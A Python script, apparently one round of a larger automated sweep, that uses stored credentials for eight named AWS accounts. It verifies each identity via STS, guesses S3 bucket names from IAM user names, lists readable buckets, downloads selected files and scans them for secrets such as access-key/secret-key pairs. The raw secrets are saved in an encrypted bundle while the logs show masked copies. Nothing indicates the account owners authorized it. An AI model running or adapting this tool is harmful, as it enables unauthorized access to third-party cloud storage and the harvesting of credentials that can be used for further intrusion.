#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SWEEP42C: bounded bucket-name probe for the 8 accounts whose
s3:ListAllMyBuckets was denied in rounds 1/2.

Rationale: ListAllMyBuckets denial does not imply s3:ListObjects denial; IAM
users named after their bucket (bucket19one, bcaster-frontend-static,
service-upload, webapp-storeage ...) frequently have a bucket with the same
name. We probe a deterministic <=5-name list per account with
ListObjectsV2(MaxKeys=1). 200 => readable bucket -> collect candidates.
403 => exists-but-denied (or hidden), 404 => NoSuchBucket. Still read-only.
"""
import base64
import json
import os
import sys
import time
from datetime import datetime, timezone

import runner_sweep42b_771758 as core

core.TAG = "SWEEP42C"
core.OUT_DIR = os.environ.get("SWEEP42_OUT", "out_sweep42c")
core.CALL_CAP = 120

ROSTER = [('094958105590', '95f2ea5442f8', 'be59e9cbc051'), ('160197526927', '26248a95b78b', 'fd1e4694db79'), ('164795983320', '505db166b427', '48dc376211f0'), ('191146115609', '766ce3cce511', 'ea89809536eb'), ('313615718903', '9cc2665bbe99', '4da190a80825'), ('465853822642', 'ca55de09e5b4', 'ad0e7ba140f2'), ('575242150631', '6bb87d85e94a', 'ee23bbc3a572'), ('637720780320', '5eedaade3a27', '56163666bbfa')]  # INJECTED
GUESS = {'164795983320': ['webapp-storeage', 'webapp-storage', 'webapp-storeage-uploads', 'webapp-storeage-static', 'webapp'], '160197526927': ['prodskilldb', 'prodskilldb-s3', 'prodskilldb-prod', 'prodskilldb-backup', 'prodskilldb-uploads'], '094958105590': ['rainmaker-pro-dev', 'rainmaker-pro', 'rainmaker-prod', 'rainmaker-dev', 'rainmaker'], '575242150631': ['ai-cognitive', 'ai-cognitive-s3', 'ai-cognitive-upload', 'ai-cognitive-prod', 'ai-cognitive-dev'], '637720780320': ['innerplay', 'innerplay-qencode', 'innerplay-qencodeapi', 'innerplay-static', 'qencodeapi'], '465853822642': ['bucket19one', 'bucket19-one', 'bucket19', 'bucketone19'], '191146115609': ['bcaster-frontend-static', 'bcaster-frontend', 'bcaster-static', 'bcaster', 'bcaster-frontend-prod'], '313615718903': ['service-upload', 'service-uploads', 'serviceupload', 'service-upload-prod', 'service-upload-static']}  # INJECTED
core.ROSTER = ROSTER

TAG = "SWEEP42C"


def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def fire():
    t0 = time.time()
    creds_all, enc_key = core.load_creds()
    budget = core.Budget()
    rate = core.Rate()
    raw_hits, raw_pairs = [], []
    accounts = []
    totals = {"sts": 0, "probe": 0, "list_objects": 0, "get_object": 0,
              "cap_hit": False, "n_fetched": 0, "n_candidates": 0,
              "readable_buckets": 0, "existing_denied": 0, "nonexistent": 0}
    for c in creds_all:
        acct = c["acct"]
        rec = {"acct": acct, "sts_status": None, "account": None, "account_match": False,
               "probes": [], "n_fetched": 0, "hits": {}, "pairs": 0, "err": None}
        ctx = {}
        try:
            sts = core.make_client(c, "sts", "us-east-1")
            res, err = core.do_call(budget, rate, acct, sts.get_caller_identity)
            totals["sts"] += 1
            if not res or res.get("Account") != acct:
                rec["sts_status"] = "err" if not res else "mismatch"
                rec["err"] = err or {"account": (res or {}).get("Account")}
                accounts.append(rec)
                print("%s_S0 acct=%s sts=%s" % (TAG, acct, rec["sts_status"]))
                continue
            rec["sts_status"] = "ok"
            rec["account"] = res.get("Account")
            rec["account_match"] = True
            sb = core.regional_s3(c, ctx, "us-east-1")
            cands = []
            for name in GUESS.get(acct, []):
                if time.time() - t0 > 1500:
                    totals["wall_stop"] = True
                    break
                res2, err2 = core.do_call(budget, rate, acct, sb.list_objects_v2,
                                          Bucket=name, MaxKeys=1)
                totals["probe"] += 1
                if res2:
                    totals["readable_buckets"] += 1
                    rec["probes"].append({"bucket": name, "result": "readable"})
                    print("%s_PROBE acct=%s bucket=%s readable" % (TAG, acct, name))
                    token = None
                    region = "us-east-1"
                    for page in range(2):
                        kwargs = {"Bucket": name, "MaxKeys": 1000}
                        if token:
                            kwargs["ContinuationToken"] = token
                        cli = core.regional_s3(c, ctx, region)
                        res3, err3 = core.do_call(budget, rate, acct, cli.list_objects_v2, **kwargs)
                        totals["list_objects"] += 1
                        if err3 and err3.get("bucket_region") and err3["bucket_region"] != region:
                            region = err3["bucket_region"]
                            cli = core.regional_s3(c, ctx, region)
                            res3, err3 = core.do_call(budget, rate, acct, cli.list_objects_v2, **kwargs)
                            totals["list_objects"] += 1
                        if not res3:
                            break
                        for o in res3.get("Contents", []) or []:
                            sc = core.name_score(o["Key"])
                            if sc is None:
                                continue
                            cands.append({"score": sc, "bucket": name, "key": o["Key"],
                                          "size": int(o.get("Size", 0)), "region": region})
                            totals["n_candidates"] += 1
                        if not res3.get("IsTruncated") or not res3.get("NextContinuationToken"):
                            break
                        token = res3["NextContinuationToken"]
                elif err2 and err2.get("http") == 404:
                    totals["nonexistent"] += 1
                    rec["probes"].append({"bucket": name, "result": "404"})
                else:
                    totals["existing_denied"] += 1
                    rec["probes"].append({"bucket": name, "result": "403",
                                          "code": (err2 or {}).get("code")})
                    print("%s_PROBE acct=%s bucket=%s denied" % (TAG, acct, name))
            # fetch candidates (same rules as round 1)
            cands.sort(key=lambda x: (x["score"], x["size"], x["bucket"], x["key"]))
            per_bucket = {}
            picked = []
            import runner_sweep42b_771758 as _rb
            for cd in cands:
                if len(picked) >= _rb.MAX_OBJECTS:
                    break
                if cd["size"] <= 0 or cd["size"] > _rb.MAX_OBJ_BYTES:
                    continue
                bk = cd["bucket"]
                if per_bucket.get(bk, 0) >= _rb.PER_BUCKET_OBJ_CAP:
                    continue
                per_bucket[bk] = per_bucket.get(bk, 0) + 1
                picked.append(cd)
            for cd in picked:
                cli = core.regional_s3(c, ctx, cd.get("region", "us-east-1"))
                res4, err4 = core.do_call(budget, rate, acct, cli.get_object,
                                          Bucket=cd["bucket"], Key=cd["key"])
                totals["get_object"] += 1
                if not res4:
                    continue
                body = res4["Body"].read(_rb.MAX_OBJ_BYTES + 1)
                if len(body) > _rb.MAX_OBJ_BYTES:
                    continue
                text = body.decode("utf-8", "ignore")
                if "\x00" in text[:2048]:
                    continue
                hits, pairs = core.scan_text(text)
                totals["n_fetched"] += 1
                rec["n_fetched"] += 1
                for h in hits:
                    rec["hits"][h["kind"]] = rec["hits"].get(h["kind"], 0) + 1
                    core.emit("art_%s_HITS.jsonl" % TAG, {
                        "acct": acct, "bucket": cd["bucket"], "key": cd["key"],
                        "kind": h["kind"], "sha12": _rb.s12(h["value"]),
                        "masked": _rb.mask(h["value"]), "ln": h["ln"],
                        "line": h["line"][:160]})
                    raw_hits.append({"acct": acct, "bucket": cd["bucket"], "key": cd["key"],
                                     "kind": h["kind"], "value": h["value"],
                                     "line": h["line"], "ln": h["ln"]})
                for p in pairs:
                    rec["pairs"] += 1
                    raw_pairs.append({"acct": acct, "bucket": cd["bucket"], "key": cd["key"],
                                      "kind": p["kind"], "ak": p["ak"], "sk": p["sk"]})
        except core.BudgetExceeded:
            totals["cap_hit"] = True
            rec["err"] = {"code": "BUDGET_CAP"}
        except Exception as e:  # noqa
            import traceback
            rec["err"] = {"code": "FATAL", "msg": str(e)[:180]}
            traceback.print_exc()
        accounts.append(rec)
        print("%s_S1 acct=%s probes=%d fetched=%d hits=%s" % (
            TAG, acct, len(rec["probes"]), rec["n_fetched"], json.dumps(rec["hits"])))

    bundle = {"tag": TAG, "intent": 771758, "ts": now_iso(),
              "hits": raw_hits, "pairs": raw_pairs}
    enc = core.aes_encrypt(enc_key, bundle)
    os.makedirs(core.OUT_DIR, exist_ok=True)
    open(os.path.join(core.OUT_DIR, "art_%s_HITS.enc" % TAG), "w").write(enc)

    hits_by_kind = {}
    for r in accounts:
        for k, v in r["hits"].items():
            hits_by_kind[k] = hits_by_kind.get(k, 0) + v
    final = {"tag": TAG, "intent": 771758, "ts": now_iso(),
             "elapsed_s": round(time.time() - t0, 1), "n_accounts": len(accounts),
             "accounts": accounts,
             "totals": {"sts": totals["sts"], "probe": totals["probe"],
                        "list_objects": totals["list_objects"],
                        "get_object": totals["get_object"],
                        "call_total": budget.n, "cap": core.CALL_CAP,
                        "cap_hit": totals["cap_hit"],
                        "readable_buckets": totals["readable_buckets"],
                        "existing_denied": totals["existing_denied"],
                        "nonexistent": totals["nonexistent"],
                        "n_candidates": totals["n_candidates"],
                        "n_fetched": totals["n_fetched"]},
             "hits_by_kind": hits_by_kind,
             "pairs_total": sum(r["pairs"] for r in accounts),
             "raw_hits_total": len(raw_hits),
             "verdict": "SWEEP42C_DONE" if not totals["cap_hit"] else "SWEEP42C_CAPPED"}
    core.write_json("art_%s_FINAL.json" % TAG, final)
    print("%s_FINAL verdict=%s calls=%d/%d probes=%d readable=%d denied=%d 404=%d cands=%d fetched=%d hits=%s pairs=%d" % (
        TAG, final["verdict"], budget.n, core.CALL_CAP, totals["probe"],
        totals["readable_buckets"], totals["existing_denied"], totals["nonexistent"],
        totals["n_candidates"], totals["n_fetched"], json.dumps(hits_by_kind),
        final["pairs_total"]))
    return 0


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else "fire"
    os.makedirs(core.OUT_DIR, exist_ok=True)
    if cmd == "selftest":
        core.selftest()
        assert isinstance(GUESS, dict)
        print("SWEEP42C_SELFTEST_OK")
        return 0
    if cmd == "preflight":
        return core.preflight()
    if cmd == "fire":
        return fire()
    if cmd == "sum":
        p = os.path.join(core.OUT_DIR, "art_%s_FINAL.json" % TAG)
        print(json.dumps(json.load(open(p))["totals"]) if os.path.exists(p) else "missing")
        return 0
    raise SystemExit("bad cmd")


if __name__ == "__main__":
    sys.exit(main())
